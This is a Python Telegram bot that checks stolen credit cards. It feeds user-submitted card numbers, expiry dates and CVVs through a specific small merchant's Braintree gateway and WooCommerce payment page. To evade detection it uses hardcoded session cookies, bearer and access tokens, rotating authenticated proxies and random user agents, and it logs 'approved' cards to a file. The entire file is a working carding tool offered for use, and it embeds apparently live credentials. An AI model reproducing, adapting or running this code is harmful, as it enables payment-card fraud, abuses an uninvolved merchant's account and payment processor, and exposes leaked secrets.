#!/usr/bin/env python3
"""
Braintree Auth Gateway Telegram Checker Bot
Credits: @Eleosvanberg
Modified: Telegram Bot Version
"""

import re
import json
import time
import random
import os
import requests
import uuid
from urllib.parse import parse_qs, urlparse
from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup
from telegram.ext import Application, CommandHandler, MessageHandler, filters, ContextTypes
import logging

# ==================== BOT CONFIGURATION ====================
# CHANGE THIS TO YOUR BOT TOKEN FROM @BotFather
BOT_TOKEN = "YOUR_BOT_TOKEN_HERE"

# AUTHORIZED USER IDS (Leave empty [] to allow all users, or add user IDs like [123456789, 987654321])
AUTHORIZED_USERS = []  # Example: [123456789, 987654321]

# Admin User IDs (can manage bot settings)
ADMIN_USERS = []  # Example: [123456789]

# Gateway Configuration
GATE = 'Braintree Auth'
CREDITS = "@Eleosvanberg"

# Braintree Authorization Token - UPDATE THIS WHEN EXPIRED
BRAINTREE_AUTH_TOKEN = 'Bearer eyJraWQiOiIyMDE4MDQyNjE2LXByb2R1Y3Rpb24iLCJpc3MiOiJodHRwczovL2FwaS5icmFpbnRyZWVnYXRld2F5LmNvbSIsImFsZyI6IkVTMjU2In0.eyJleHAiOjE3NjQ1Mjg5ODIsImp0aSI6ImZiZGIwYmViLWFjZWQtNGJhNS05ZTI4LTE1MWM2YTUxYWY1ZCIsInN1YiI6InpnbWp6NmJrNHNoc2syemQiLCJpc3MiOiJodHRwczovL2FwaS5icmFpbnRyZWVnYXRld2F5LmNvbSIsIm1lcmNoYW50Ijp7InB1YmxpY19pZCI6InpnbWp6NmJrNHNoc2syemQiLCJ2ZXJpZnlfY2FyZF9ieV9kZWZhdWx0Ijp0cnVlLCJ2ZXJpZnlfd2FsbGV0X2J5X2RlZmF1bHQiOmZhbHNlfSwicmlnaHRzIjpbIm1hbmFnZV92YXVsdCJdLCJzY29wZSI6WyJCcmFpbnRyZWU6VmF1bHQiLCJCcmFpbnRyZWU6Q2xpZW50U0RLIl0sIm9wdGlvbnMiOnsibWVyY2hhbnRfYWNjb3VudF9pZCI6InVuY2xlamltc3dvcm1mYXJtX2luc3RhbnRfMiJ9fQ.A3DWtnvlGGgJhQDHRxGnBA7IKUMijrtiwzQ2eSjKwfLDv7jaCABecmZOmeYh78Bv8fatr7K2EsBxZTZG3ALWmg'

# Cookie dictionary - UPDATE THESE COOKIES WITH FRESH ONES WHEN EXPIRED
COOKIES = {
    'wffn_traffic_source': 'https://web.telegram.org/',
    'wffn_flt': '2025-11-29 13:49:26',
    'wffn_timezone': 'Asia/Calcutta',
    'wffn_is_mobile': 'false',
    'wffn_browser': 'Chrome',
    'wffn_referrer': 'https://web.telegram.org/',
    'wffn_fl_url': '/my-account/add-payment-method/',
    'pys_session_limit': 'true',
    'pys_first_visit': 'true',
    'pysTrafficSource': 'web.telegram.org',
    'pys_landing_page': 'https://unclejimswormfarm.com/my-account/add-payment-method/',
    'last_pys_landing_page': 'https://unclejimswormfarm.com/my-account/add-payment-method/',
    '_fbp': 'fb.1.1764442166999.1505560547',
    '_sn_n': '{"a":{"i":"6a122342-0f42-49c7-a5bc-9d2639ad0431"}}',
    '_privy_8F3EC078DE68D0B68FEBAEF8': '%7B%22uuid%22%3A%2239818072-7917-434b-9136-1b565246f566%22%2C%22variations%22%3A%7B%7D%2C%22country_code%22%3A%22IN%22%2C%22region_code%22%3A%22IN_MH%22%2C%22postal_code%22%3A%22411005%22%7D',
    'pbid': 'bff67a10a5aec92b561200c0e965f937b684931b275b6ea46586b8a402768a13',
    'fkcart_cart_qty': '0',
    'fkcart_cart_total': '%3Cspan%20class%3D%22woocommerce-Price-amount%20amount%22%3E%3Cbdi%3E%3Cspan%20class%3D%22woocommerce-Price-currencySymbol%22%3E%26%2336%3B%3C%2Fspan%3E0.00%3C%2Fbdi%3E%3C%2Fspan%3E',
    'privy_suppress_847549': '1764442179',
    'wordpress_logged_in_85fef195652c1ef4b9475a181a708e91': 'gokubha0099%7C1765651844%7Crod1ZJfUuYXC4Re6yLaaFb5camGGWryVbONEGYqhQVc%7C21992f77af9a5e973a07dd2279a0cf77a20b57e50046d5914b10b173836ac41c',
    'wfwaf-authcookie-b9882bc2976160e9079fcbdfbedc8f68': '162284%7Cother%7Cread%7C3f88db7aeb461623461d785d2472429773cc0212fe0f89d395de2f1b3d1969b0',
    '_sn_a': '{"a":{"s":1764442167136,"l":"https://unclejimswormfarm.com/my-account/add-payment-method/"},"v":"c14dfa9b-bd40-4b83-801a-4825e130ebf8"}',
    'sbjs_migrations': '1418474375998%3D1',
    'sbjs_current_add': 'fd%3D2025-11-29%2019%3A25%3A58%7C%7C%7Cep%3Dhttps%3A%2F%2Funclejimswormfarm.com%2Fmy-account%2Fadd-payment-method%2F%7C%7C%7Crf%3Dhttps%3A%2F%2Funclejimswormfarm.com%2Fmy-account%2Fadd-payment-method%2F',
    'sbjs_first_add': 'fd%3D2025-11-29%2019%3A25%3A58%7C%7C%7Cep%3Dhttps%3A%2F%2Funclejimswormfarm.com%2Fmy-account%2Fadd-payment-method%2F%7C%7C%7Crf%3Dhttps%3A%2F%2Funclejimswormfarm.com%2Fmy-account%2Fadd-payment-method%2F',
    'sbjs_current': 'typ%3Dtypein%7C%7C%7Csrc%3D%28direct%29%7C%7C%7Cmdm%3D%28none%29%7C%7C%7Ccmp%3D%28none%29%7C%7C%7Ccnt%3D%28none%29%7C%7C%7Ctrm%3D%28none%29%7C%7C%7Cid%3D%28none%29%7C%7C%7Cplt%3D%28none%29%7C%7C%7Cfmt%3D%28none%29%7C%7C%7Ctct%3D%28none%29',
    'sbjs_first': 'typ%3Dtypein%7C%7C%7Csrc%3D%28direct%29%7C%7C%7Cmdm%3D%28none%29%7C%7C%7Ccmp%3D%28none%29%7C%7C%7Ccnt%3D%28none%29%7C%7C%7Ctrm%3D%28none%29%7C%7C%7Cid%3D%28none%29%7C%7C%7Cplt%3D%28none%29%7C%7C%7Cfmt%3D%28none%29%7C%7C%7Ctct%3D%28none%29',
    'sbjs_udata': 'vst%3D1%7C%7C%7Cuip%3D%28none%29%7C%7C%7Cuag%3DMozilla%2F5.0%20%28Windows%20NT%2010.0%3B%20Win64%3B%20x64%29%20AppleWebKit%2F537.36%20%28KHTML%2C%20like%20Gecko%29%20Chrome%2F142.0.0.0%20Safari%2F537.36',
    'pys_start_session': 'true',
    'last_pysTrafficSource': 'direct',
    'SNS': '1',
    '_sn_m': '{"r":{"n":0,"r":"unclejimswormfarm"}}',
    'sbjs_session': 'pgs%3D20%7C%7C%7Ccpg%3Dhttps%3A%2F%2Funclejimswormfarm.com%2Fmy-account%2Fadd-payment-method%2F',
}

# Nonce value - UPDATE THIS WHEN EXPIRED
NONCE_VALUE = '87fdfd1680'

# Proxy Configuration - Rotating proxies for requests
PROXIES_LIST = [
    {
        'http': 'http://1zSROyqOcIW6GkAz:zc3Xr2BpnYmE0Tb0@geo.g-w.info:10080',
        'https': 'http://1zSROyqOcIW6GkAz:zc3Xr2BpnYmE0Tb0@geo.g-w.info:10080'
    },
    {
        'http': 'http://oYWrVFpFkck6b5DA:AS2DJ7LsW7VCeGIH@geo.g-w.info:10080',
        'https': 'http://oYWrVFpFkck6b5DA:AS2DJ7LsW7VCeGIH@geo.g-w.info:10080'
    },
    {
        'http': 'http://pCMUNnNhZWMtrAbO:miJQyLP8hKJK5Ljn@geo.g-w.info:10080',
        'https': 'http://pCMUNnNhZWMtrAbO:miJQyLP8hKJK5Ljn@geo.g-w.info:10080'
    },
    {
        'http': 'http://hBBX9QHF0J8wI5o4:ailicyJ2D1Jen2aH@geo.g-w.info:10080',
        'https': 'http://hBBX9QHF0J8wI5o4:ailicyJ2D1Jen2aH@geo.g-w.info:10080'
    },
    {
        'http': 'http://E8c08jvgd1T3fzMS:cohkzU4yNrfGXXHc@geo.g-w.info:10080',
        'https': 'http://E8c08jvgd1T3fzMS:cohkzU4yNrfGXXHc@geo.g-w.info:10080'
    }
]

# Set to True to use proxies, False to disable
USE_PROXIES = True

# Retry configuration
MAX_RETRIES = 3
WAIT_TIME = 20  # seconds

# Setup logging
logging.basicConfig(
    format='%(asctime)s - %(name)s - %(levelname)s - %(message)s',
    level=logging.INFO
)
logger = logging.getLogger(__name__)

# Statistics
user_stats = {}


def get_str(string, start, end):
    """Extract substring between start and end markers"""
    try:
        str_split = string.split(start)
        if len(str_split) > 1:
            return str_split[1].split(end)[0]
    except:
        pass
    return ""


def gen_random_user_agent():
    """Generate a random User-Agent string"""
    platforms = ['Windows NT 10.0', 'Windows NT 11.0', 'Macintosh']
    chrome_versions = [f'{random.randint(120, 142)}.0.{random.randint(0, 9999)}.{random.randint(0, 999)}' for _ in range(3)]
    
    platform = random.choice(platforms)
    chrome_version = random.choice(chrome_versions)
    
    return f'Mozilla/5.0 ({platform}; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/{chrome_version} Safari/537.36'


def get_random_proxy():
    """Get a random proxy from the proxy list"""
    if USE_PROXIES and PROXIES_LIST:
        proxy = random.choice(PROXIES_LIST)
        logger.info(f"Using proxy: {proxy['http'].split('@')[1]}")
        return proxy
    return None


def parse_card_info(lista):
    """Parse card information from input string"""
    # Extract all digit sequences
    matches = re.findall(r'(\d+)', lista)
    
    if len(matches) >= 4:
        cc = matches[0]
        mes = matches[1].zfill(2)  # Ensure 2 digits for month
        ano = matches[2]
        cvv = matches[3]
        
        # Handle 2-digit year
        if len(ano) == 2:
            ano = '20' + ano
        
        return cc, mes, ano, cvv
    
    return None, None, None, None


def generate_session_id():
    """Generate a random session ID"""
    return str(uuid.uuid4())


def get_braintree_nonce(cc, mes, ano, cvv):
    """Get Braintree nonce by tokenizing the card"""
    session_id = generate_session_id()
    
    headers = {
        'accept': '*/*',
        'accept-language': 'en-US,en;q=0.6',
        'authorization': BRAINTREE_AUTH_TOKEN,
        'braintree-version': '2018-05-10',
        'content-type': 'application/json',
        'origin': 'https://unclejimswormfarm.com',
        'referer': 'https://unclejimswormfarm.com/',
        'sec-ch-ua': '"Chromium";v="142", "Brave";v="142", "Not_A Brand";v="99"',
        'sec-ch-ua-mobile': '?0',
        'sec-ch-ua-platform': '"Windows"',
        'sec-fetch-dest': 'empty',
        'sec-fetch-mode': 'cors',
        'sec-fetch-site': 'cross-site',
        'user-agent': gen_random_user_agent(),
    }
    
    # GraphQL mutation to tokenize card
    json_data = {
        'clientSdkMetadata': {
            'source': 'client',
            'integration': 'custom',
            'sessionId': session_id,
        },
        'query': '''mutation TokenizeCreditCard($input: TokenizeCreditCardInput!) {
            tokenizeCreditCard(input: $input) {
                token
                creditCard {
                    bin
                    brandCode
                    last4
                    expirationMonth
                    expirationYear
                    binData {
                        prepaid
                        healthcare
                        debit
                        durbinRegulated
                        commercial
                        payroll
                        issuingBank
                        countryOfIssuance
                        productId
                    }
                }
            }
        }''',
        'variables': {
            'input': {
                'creditCard': {
                    'number': cc,
                    'expirationMonth': mes,
                    'expirationYear': ano,
                    'cvv': cvv,
                },
                'options': {
                    'validate': False
                }
            }
        },
        'operationName': 'TokenizeCreditCard'
    }
    
    try:
        proxy = get_random_proxy()
        response = requests.post(
            'https://payments.braintree-api.com/graphql',
            headers=headers,
            json=json_data,
            proxies=proxy,
            timeout=30
        )
        
        result = response.json()
        
        # Extract token from response
        if 'data' in result and 'tokenizeCreditCard' in result['data']:
            token = result['data']['tokenizeCreditCard']['token']
            return token
        else:
            return None
            
    except Exception as e:
        logger.error(f"Error getting nonce: {str(e)}")
        return None


def check_card(lista):
    """Main function to check card validity"""
    # Parse card info
    cc, mes, ano, cvv = parse_card_info(lista)
    
    if not all([cc, mes, ano, cvv]):
        return {
            "Status": "𝗗𝗲𝗰𝗹𝗶𝗻𝗲𝗱 ❌",
            "Response": "Invalid card format",
            "Took": "0.0",
            "Retries": 0
        }
    
    retry_count = 0
    start_time = time.time()
    
    # Step 1: Get Braintree nonce
    logger.info(f"Getting nonce for card: {cc[:6]}...{cc[-4:]}")
    nonce = get_braintree_nonce(cc, mes, ano, cvv)
    
    if not nonce:
        return {
            "Status": "𝗗𝗲𝗰𝗹𝗶𝗻𝗲𝗱 ❌",
            "Response": "Failed to tokenize card - Invalid card or expired token",
            "Took": f"{time.time() - start_time:.1f}",
            "Retries": retry_count
        }
    
    logger.info(f"Got nonce: {nonce[:20]}...")
    
    # Step 2: Submit payment method with nonce
    headers = {
        'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8',
        'accept-language': 'en-US,en;q=0.6',
        'cache-control': 'max-age=0',
        'content-type': 'application/x-www-form-urlencoded',
        'origin': 'https://unclejimswormfarm.com',
        'referer': 'https://unclejimswormfarm.com/my-account/add-payment-method/',
        'sec-ch-ua': '"Chromium";v="142", "Brave";v="142", "Not_A Brand";v="99"',
        'sec-ch-ua-mobile': '?0',
        'sec-ch-ua-platform': '"Windows"',
        'sec-fetch-dest': 'document',
        'sec-fetch-mode': 'navigate',
        'sec-fetch-site': 'same-origin',
        'sec-fetch-user': '?1',
        'upgrade-insecure-requests': '1',
        'user-agent': gen_random_user_agent(),
    }
    
    data = {
        'payment_method': 'braintree_cc',
        'braintree_cc_nonce_key': nonce,
        'braintree_cc_device_data': '',
        'braintree_cc_3ds_nonce_key': '',
        'braintree_cc_config_data': '{"environment":"production","clientApiUrl":"https://api.braintreegateway.com:443/merchants/zgmjz6bk4shsk2zd/client_api","assetsUrl":"https://assets.braintreegateway.com","analytics":{"url":"https://client-analytics.braintreegateway.com/zgmjz6bk4shsk2zd"},"merchantId":"zgmjz6bk4shsk2zd","venmo":"off","graphQL":{"url":"https://payments.braintree-api.com/graphql","features":["tokenize_credit_cards"]},"applePayWeb":{"countryCode":"US","currencyCode":"USD","merchantIdentifier":"zgmjz6bk4shsk2zd","supportedNetworks":["visa","mastercard","amex","discover"]},"challenges":["cvv"],"creditCards":{"supportedCardTypes":["American Express","Discover","JCB","MasterCard","Visa","UnionPay"]},"threeDSecureEnabled":false,"threeDSecure":null,"androidPay":{"displayName":"Uncle Jims Worm Farm","enabled":true,"environment":"production","googleAuthorizationFingerprint":"eyJraWQiOiIyMDE4MDQyNjE2LXByb2R1Y3Rpb24iLCJpc3MiOiJodHRwczovL2FwaS5icmFpbnRyZWVnYXRld2F5LmNvbSIsImFsZyI6IkVTMjU2In0.eyJleHAiOjE3NjQ3MDE3NjAsImp0aSI6IjkzMWE0OTliLTE1MDktNDUzMS04N2NlLWZhZDNmODYyMWM1YSIsInN1YiI6InpnbWp6NmJrNHNoc2syemQiLCJpc3MiOiJodHRwczovL2FwaS5icmFpbnRyZWVnYXRld2F5LmNvbSIsIm1lcmNoYW50Ijp7InB1YmxpY19pZCI6InpnbWp6NmJrNHNoc2syemQiLCJ2ZXJpZnlfY2FyZF9ieV9kZWZhdWx0Ijp0cnVlLCJ2ZXJpZnlfd2FsbGV0X2J5X2RlZmF1bHQiOmZhbHNlfSwicmlnaHRzIjpbInRva2VuaXplX2FuZHJvaWRfcGF5Il0sIm9wdGlvbnMiOnt9fQ.hGLrXUvCzc2BVbQtb5_gWKss8JUSwb6RJ2v0a-6TbqN9lgnOvcf9CEi2sMuZxmrXJHDSXASqYrIsF1QkeNMV4Q","paypalClientId":"ATLxCsU3hyoXL6tIuU4X5FH4zBJ7BoD_-BTfhyHrYdFqbzLhqY7GIKNOrpCIPU4WDpdzZ3XUALu6971a","supportedNetworks":["visa","mastercard","amex","discover"]},"payWithVenmo":{"merchantId":"3119910952783315598","accessToken":"access_token$production$zgmjz6bk4shsk2zd$c0462a05c55ebba64c943763ea0be348","environment":"production","enrichedCustomerDataEnabled":false},"paypalEnabled":false}',
        'woocommerce-add-payment-method-nonce': NONCE_VALUE,
        '_wp_http_referer': '/my-account/add-payment-method/',
        'woocommerce_add_payment_method': '1',
    }
    
    try:
        proxy = get_random_proxy()
        response = requests.post(
            'https://unclejimswormfarm.com/my-account/add-payment-method/',
            cookies=COOKIES,
            headers=headers,
            data=data,
            proxies=proxy,
            timeout=30
        )
        
        result = response.text
        total_time = time.time() - start_time
        
        # Analyze response
        if "Nice! New payment method added" in result or "Payment method successfully added" in result:
            # Save to file
            with open('Braintree_Auth.txt', 'a') as f:
                f.write(lista + '\n')
            
            return {
                "Status": "𝗔𝗽𝗽𝗿𝗼𝘃𝗲𝗱 ✅",
                "Response": "Approved - CVV Match",
                "Took": f"{total_time:.1f}",
                "Retries": retry_count
            }
        
        # Check for specific error messages
        elif "risk_threshold" in result.lower() or "risk threshold" in result.lower():
            return {
                "Status": "𝗗𝗲𝗰𝗹𝗶𝗻𝗲𝗱 ❌",
                "Response": "Risk Threshold Exceeded",
                "Took": f"{total_time:.1f}",
                "Retries": retry_count
            }
        
        elif "insufficient" in result.lower():
            return {
                "Status": "𝗗𝗲𝗰𝗹𝗶𝗻𝗲𝗱 ❌",
                "Response": "Insufficient Funds",
                "Took": f"{total_time:.1f}",
                "Retries": retry_count
            }
        
        elif "do not honor" in result.lower() or "do_not_honor" in result.lower():
            return {
                "Status": "𝗗𝗲𝗰𝗹𝗶𝗻𝗲𝗱 ❌",
                "Response": "Do Not Honor",
                "Took": f"{total_time:.1f}",
                "Retries": retry_count
            }
        
        elif "card_declined" in result.lower() or "card declined" in result.lower():
            return {
                "Status": "𝗗𝗲𝗰𝗹𝗶𝗻𝗲𝗱 ❌",
                "Response": "Card Declined",
                "Took": f"{total_time:.1f}",
                "Retries": retry_count
            }
        
        elif "incorrect_cvc" in result.lower() or "security code" in result.lower():
            return {
                "Status": "𝗗𝗲𝗰𝗹𝗶𝗻𝗲𝗱 ❌",
                "Response": "Incorrect CVV",
                "Took": f"{total_time:.1f}",
                "Retries": retry_count
            }
        
        elif "expired" in result.lower():
            return {
                "Status": "𝗗𝗲𝗰𝗹𝗶𝗻𝗲𝗱 ❌",
                "Response": "Expired Card",
                "Took": f"{total_time:.1f}",
                "Retries": retry_count
            }
        
        else:
            # Try to extract error message from HTML
            error_pattern = r'<ul class="woocommerce-error"[^>]*>.*?<li>(.*?)</li>'
            match = re.search(error_pattern, result, re.DOTALL)
            
            if match:
                error_text = re.sub(r'<[^>]+>', '', match.group(1)).strip()
                message = error_text[:100]  # Limit length
            else:
                message = "Card Declined"
            
            return {
                "Status": "𝗗𝗲𝗰𝗹𝗶𝗻𝗲𝗱 ❌",
                "Response": message,
                "Took": f"{total_time:.1f}",
                "Retries": retry_count
            }
    
    except Exception as e:
        return {
            "Status": "𝗗𝗲𝗰𝗹𝗶𝗻𝗲𝗱 ❌",
            "Response": f"Request Error: {str(e)}",
            "Took": f"{time.time() - start_time:.1f}",
            "Retries": retry_count
        }


# ==================== TELEGRAM BOT HANDLERS ====================

def is_authorized(user_id):
    """Check if user is authorized to use the bot"""
    if not AUTHORIZED_USERS:  # If list is empty, allow all users
        return True
    return user_id in AUTHORIZED_USERS or user_id in ADMIN_USERS


def is_admin(user_id):
    """Check if user is admin"""
    return user_id in ADMIN_USERS


def update_stats(user_id, status):
    """Update user statistics"""
    if user_id not in user_stats:
        user_stats[user_id] = {"total": 0, "approved": 0, "declined": 0}
    
    user_stats[user_id]["total"] += 1
    if "𝗔𝗽𝗽𝗿𝗼𝘃𝗲𝗱" in status:
        user_stats[user_id]["approved"] += 1
    else:
        user_stats[user_id]["declined"] += 1


async def start_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /start command"""
    user = update.effective_user
    user_id = user.id
    
    if not is_authorized(user_id):
        await update.message.reply_text(
            "❌ <b>Unauthorized Access</b>\n\n"
            "You are not authorized to use this bot.\n"
            "Contact the admin for access.",
            parse_mode='HTML'
        )
        return
    
    welcome_message = (
        f"👋 <b>Welcome {user.first_name}!</b>\n\n"
        f"🔐 <b>Gateway:</b> {GATE}\n"
        f"👨‍💻 <b>Credits:</b> {CREDITS}\n\n"
        f"📝 <b>How to use:</b>\n"
        f"• Send card in format: <code>CC|MM|YY|CVV</code>\n"
        f"• Or use: <code>/check CC|MM|YY|CVV</code>\n\n"
        f"📊 <b>Commands:</b>\n"
        f"• /check - Check a card\n"
        f"• /stats - View your statistics\n"
        f"• /help - Show help message\n\n"
        f"⚡ <b>Status:</b> Online & Ready!"
    )
    
    await update.message.reply_text(welcome_message, parse_mode='HTML')


async def help_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /help command"""
    help_text = (
        "📚 <b>Bot Help Guide</b>\n\n"
        "🔹 <b>Card Format:</b>\n"
        "<code>4532015112830366|12|2025|123</code>\n"
        "<code>5425233430109903|06|2026|456</code>\n\n"
        "🔹 <b>Supported Formats:</b>\n"
        "• CC|MM|YYYY|CVV\n"
        "• CC|MM|YY|CVV\n"
        "• CC MM YYYY CVV\n"
        "• CC/MM/YYYY/CVV\n\n"
        "🔹 <b>Commands:</b>\n"
        "• /start - Start the bot\n"
        "• /check [card] - Check a card\n"
        "• /stats - View statistics\n"
        "• /help - This message\n\n"
        f"💳 <b>Gateway:</b> {GATE}\n"
        f"👨‍💻 <b>Credits:</b> {CREDITS}"
    )
    
    await update.message.reply_text(help_text, parse_mode='HTML')


async def stats_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /stats command"""
    user_id = update.effective_user.id
    
    if not is_authorized(user_id):
        await update.message.reply_text("❌ Unauthorized access!")
        return
    
    stats = user_stats.get(user_id, {"total": 0, "approved": 0, "declined": 0})
    
    stats_message = (
        "📊 <b>Your Statistics</b>\n\n"
        f"✅ <b>Approved:</b> {stats['approved']}\n"
        f"❌ <b>Declined:</b> {stats['declined']}\n"
        f"📈 <b>Total Checked:</b> {stats['total']}\n\n"
        f"🎯 <b>Success Rate:</b> {(stats['approved']/stats['total']*100 if stats['total'] > 0 else 0):.1f}%"
    )
    
    await update.message.reply_text(stats_message, parse_mode='HTML')


async def check_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /check command"""
    user_id = update.effective_user.id
    
    if not is_authorized(user_id):
        await update.message.reply_text("❌ Unauthorized access!")
        return
    
    # Get card info from command arguments
    if context.args:
        lista = ' '.join(context.args)
    else:
        await update.message.reply_text(
            "❌ <b>Invalid Format</b>\n\n"
            "Usage: <code>/check CC|MM|YY|CVV</code>\n"
            "Example: <code>/check 4532015112830366|12|2025|123</code>",
            parse_mode='HTML'
        )
        return
    
    await process_card_check(update, lista, user_id)


async def handle_message(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle regular text messages (card input)"""
    user_id = update.effective_user.id
    
    if not is_authorized(user_id):
        await update.message.reply_text("❌ Unauthorized access!")
        return
    
    lista = update.message.text.strip()
    
    # Check if message looks like a card
    if re.search(r'\d{13,19}', lista):
        await process_card_check(update, lista, user_id)
    else:
        await update.message.reply_text(
            "❓ <b>Invalid Input</b>\n\n"
            "Please send a valid card in format:\n"
            "<code>CC|MM|YY|CVV</code>\n\n"
            "Or use /help for more information.",
            parse_mode='HTML'
        )


async def process_card_check(update: Update, lista: str, user_id: int):
    """Process card checking and send formatted response"""
    # Parse card info first to validate
    cc, mes, ano, cvv = parse_card_info(lista)
    
    if not all([cc, mes, ano, cvv]):
        await update.message.reply_text(
            "❌ <b>Invalid Card Format</b>\n\n"
            "Please use format: <code>CC|MM|YY|CVV</code>\n"
            "Example: <code>4532015112830366|12|2025|123</code>",
            parse_mode='HTML'
        )
        return
    
    # Send checking message
    checking_msg = await update.message.reply_text(
        f"🔄 <b>Checking Card...</b>\n\n"
        f"💳 <code>{cc}|{mes}|{ano}|{cvv}</code>\n"
        f"🔐 <b>Gateway:</b> {GATE}\n\n"
        f"⏳ Please wait...",
        parse_mode='HTML'
    )
    
    # Check the card
    result = check_card(lista)
    
    # Update statistics
    update_stats(user_id, result["Status"])
    
    # Format response message
    if "𝗔𝗽𝗽𝗿𝗼𝘃𝗲𝗱" in result["Status"]:
        response_message = (
            f"✅ <b>APPROVED</b> ✅\n\n"
            f"💳 <code>{cc}|{mes}|{ano}|{cvv}</code>\n\n"
            f"📝 <b>Response:</b> {result['Response']}\n"
            f"⏱ <b>Time:</b> {result['Took']}s\n"
            f"🔄 <b>Retries:</b> {result['Retries']}\n"
            f"🔐 <b>Gateway:</b> {GATE}\n"
            f"👤 <b>Checked by:</b> {update.effective_user.first_name}\n\n"
            f"💾 <b>Saved to:</b> Braintree_Auth.txt"
        )
    else:
        response_message = (
            f"❌ <b>DECLINED</b> ❌\n\n"
            f"💳 <code>{cc}|{mes}|{ano}|{cvv}</code>\n\n"
            f"📝 <b>Response:</b> {result['Response']}\n"
            f"⏱ <b>Time:</b> {result['Took']}s\n"
            f"🔄 <b>Retries:</b> {result['Retries']}\n"
            f"🔐 <b>Gateway:</b> {GATE}\n"
            f"👤 <b>Checked by:</b> {update.effective_user.first_name}"
        )
    
    # Edit the checking message with result
    await checking_msg.edit_text(response_message, parse_mode='HTML')


async def error_handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle errors"""
    logger.error(f"Update {update} caused error {context.error}")
    
    if update and update.effective_message:
        await update.effective_message.reply_text(
            "❌ <b>An error occurred!</b>\n\n"
            "Please try again later or contact admin.",
            parse_mode='HTML'
        )


def main():
    """Main entry point - Start the Telegram bot"""
    # Disable SSL warnings
    import urllib3
    urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
    
    # Check if bot token is set
    if BOT_TOKEN == "YOUR_BOT_TOKEN_HERE":
        print("❌ ERROR: Please set your BOT_TOKEN in the script!")
        print("Get your token from @BotFather on Telegram")
        return
    
    print("🤖 Starting Braintree Auth Checker Bot...")
    print(f"🔐 Gateway: {GATE}")
    print(f"👨‍💻 Credits: {CREDITS}")
    print("⏳ Initializing...\n")
    
    # Create application
    application = Application.builder().token(BOT_TOKEN).build()
    
    # Add handlers
    application.add_handler(CommandHandler("start", start_command))
    application.add_handler(CommandHandler("help", help_command))
    application.add_handler(CommandHandler("stats", stats_command))
    application.add_handler(CommandHandler("check", check_command))
    application.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, handle_message))
    
    # Add error handler
    application.add_error_handler(error_handler)
    
    # Start the bot
    print("✅ Bot started successfully!")
    print("🚀 Bot is now running... Press Ctrl+C to stop.\n")
    
    application.run_polling(allowed_updates=Update.ALL_TYPES)


if __name__ == "__main__":
    main()
